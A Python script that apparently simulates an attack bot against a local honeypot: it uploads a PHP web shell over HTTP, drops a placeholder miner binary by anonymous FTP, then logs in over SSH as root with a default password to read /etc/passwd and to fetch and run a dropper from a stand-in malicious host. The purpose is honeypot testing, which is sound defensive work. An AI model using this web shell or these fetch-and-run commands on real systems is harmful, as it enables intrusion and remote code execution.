import paramiko
import time
import requests
from ftplib import FTP
import random

def run_bot(ip="127.0.0.1"):
    print(f"[*] Starting Automated Attack Bot against {ip}")
    
    # 1. Recon Web
    try:
        print("[*] Performing Web Recon...")
        requests.get(f"http://{ip}:8080/phpmyadmin", timeout=2)
        requests.post(f"http://{ip}:8080/upload", files={'file': ('shell.php', b'<?php system($_GET["cmd"]); ?>')}, timeout=2)
    except Exception as e:
        print(f"[!] Web attack failed: {e}")

    # 2. Upload Payload via FTP
    try:
        print("[*] Uploading Payload via FTP...")
        ftp = FTP()
        ftp.connect(ip, 2121)
        ftp.login('anonymous', 'anonymous@domain.com')
        # Simulate binary
        with open("miner.elf", "wb") as f: f.write(b"\x7fELF" + b"A"*1024)
        with open("miner.elf", "rb") as f: ftp.storbinary('STOR miner.elf', f)
        ftp.quit()
    except Exception as e:
         print(f"[!] FTP attack failed: {e}")

    # 3. SSH Exploitation
    try:
        print("[*] Escalating via SSH...")
        # Assume previous brute force discovered 'root:admin'. This honeypot accepts it.
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ip, 2222, username="root", password="admin", timeout=4)
        
        commands = [
            "whoami",
            "uname -a",
            "cat /etc/passwd",
            "curl -O http://malicious.com/dropper.sh", # Triggers interaction level 3
            "chmod +x dropper.sh",
            "./dropper.sh",
            "cat /proc/cpuinfo",  # Should execute in the docker container now
            "ps aux"
        ]
        
        for cmd in commands:
            print(f"    $ {cmd}")
            stdin, stdout, stderr = client.exec_command(cmd)
            time.sleep(1) # Give honeypot rule engine time to react and setup docker if needed
            out = stdout.read().decode('utf-8')
            if out:
                print(f"    > {out.strip()[:100]}...") # truncated output
        
        client.close()
    except Exception as e:
        print(f"[!] SSH attack failed: {e}")
        
    print("[*] Bot Simulation Complete")

if __name__ == "__main__":
    run_bot()
